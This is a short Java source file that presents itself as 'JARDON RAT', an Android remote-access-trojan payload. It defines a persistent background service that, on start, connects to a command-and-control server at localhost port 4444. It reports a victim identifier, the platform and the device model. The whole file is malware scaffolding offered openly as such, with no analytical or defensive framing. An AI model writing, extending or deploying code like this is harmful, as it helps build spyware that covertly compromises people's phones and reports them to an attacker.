// JARDON RAT - Android Payload v3.0
// ID: ANDROID_20260129_192908_6DTppetm
// C2: localhost:4444

public class MainService extends Service {
    private static final String C2_SERVER = "localhost";
    private static final int C2_PORT = 4444;
    private static final String VICTIM_ID = "ANDROID_20260129_192908_6DTppetm";
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // بدء الاتصال
        connectToC2();
        return START_STICKY;
    }
    
    private void connectToC2() {
        new Thread(() -> {
            try {
                Socket socket = new Socket(C2_SERVER, C2_PORT);
                PrintWriter out = new PrintWriter(socket.getOutputStream(), true);
                out.println(VICTIM_ID + "|Android|" + Build.MODEL);
                socket.close();
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }
}
